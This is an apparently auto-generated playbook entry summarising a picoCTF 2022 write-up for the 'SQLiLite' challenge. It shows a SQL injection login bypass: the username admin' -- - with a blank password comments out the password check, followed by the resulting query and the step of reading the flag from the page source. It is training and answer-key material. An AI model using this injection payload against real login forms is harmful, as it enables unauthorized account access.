# SQLiLite

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-DD0D692F51F15999`
> Repository: Cajac/picoCTF-Writeups
> Original path: picoCTF_2022/Web_Exploitation/SQLiLite.md
> Source: https://github.com/Cajac/picoCTF-Writeups/blob/294db2d7d9e1280a11735a2e0d68c72338fec598/picoCTF_2022/Web_Exploitation/SQLiLite.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `sql_injection`
**Platform:** picoCTF
**Difficulty:** medium

## Description

Challenge link: https://learn.cylabacademy.org/library/304

## Concept

Challenge link: https://learn.cylabacademy.org/library/304

## Objective

Reproduce the documented solution for SQLiLite and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Challenge information
- Solution
- Solution (command 2)

## Phases

### analysis: Challenge information

Challenge link: https://learn.cylabacademy.org/library/304

**Expected:** Level: Medium
Points: 300
Tags: picoCTF 2022, Web Exploitation, sql
Meta Tags: Walkthrough, Walk-through, Write-up, Writeup
Author: Mubarak Mikail
 
Description:
Can you login to this website?

Try to login here.
 
Hints:
1. admin is the user you want to login as.

### exploitation: Solution

Browse to the web site at http://saturn.picoctf.net:51525/ and we find a login portal If we try to login with admin:admin we get the following error message Setting the username to admin' -- - and leaving the password blank we "end" the SQL-statement and comment out the rest of the code. The result is: Press CTRL + U or right-click anywhere on the background and select View page source to see the flag in the HTML-source. For additional information, please see the references below.

```bash
username: admin
password: <REDACTED_SECRET>
SQL query: SELECT * FROM users WHERE name='admin' AND password=<REDACTED_SECRET>'

Login failed.
```

**Expected:** username: admin' -- -
password: 
SQL query: SELECT * FROM users WHERE name='admin' -- -' AND password=''

Logged in! But can you see the flag, it is in plainsight.

### exploitation: Solution (command 2)

Browse to the web site at http://saturn.picoctf.net:51525/ and we find a login portal If we try to login with admin:admin we get the following error message Setting the username to admin' -- - and leaving the password blank we "end" the SQL-statement and comment out the rest of the code. The result is: Press CTRL + U or right-click anywhere on the background and select View page source to see the flag in the HTML-source. For additional information, please see the references below.

Documented artifact:
username: admin&#039; -- -
password: 
SQL query: SELECT * FROM users WHERE name=&#039;admin&#039; -- -&#039; AND password=<REDACTED_SECRET>;&#039;
Logged in! But can you see the flag, it is in plainsight.Your flag is: <REDACTED_FLAG>

**Expected:** username: admin' -- -
password: 
SQL query: SELECT * FROM users WHERE name='admin' -- -' AND password=''

Logged in! But can you see the flag, it is in plainsight.

## Source

- Repository: `Cajac/picoCTF-Writeups`
- Path: `picoCTF_2022/Web_Exploitation/SQLiLite.md`
- Commit: `294db2d7d9e1280a11735a2e0d68c72338fec598`
- URL: https://github.com/Cajac/picoCTF-Writeups/blob/294db2d7d9e1280a11735a2e0d68c72338fec598/picoCTF_2022/Web_Exploitation/SQLiLite.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
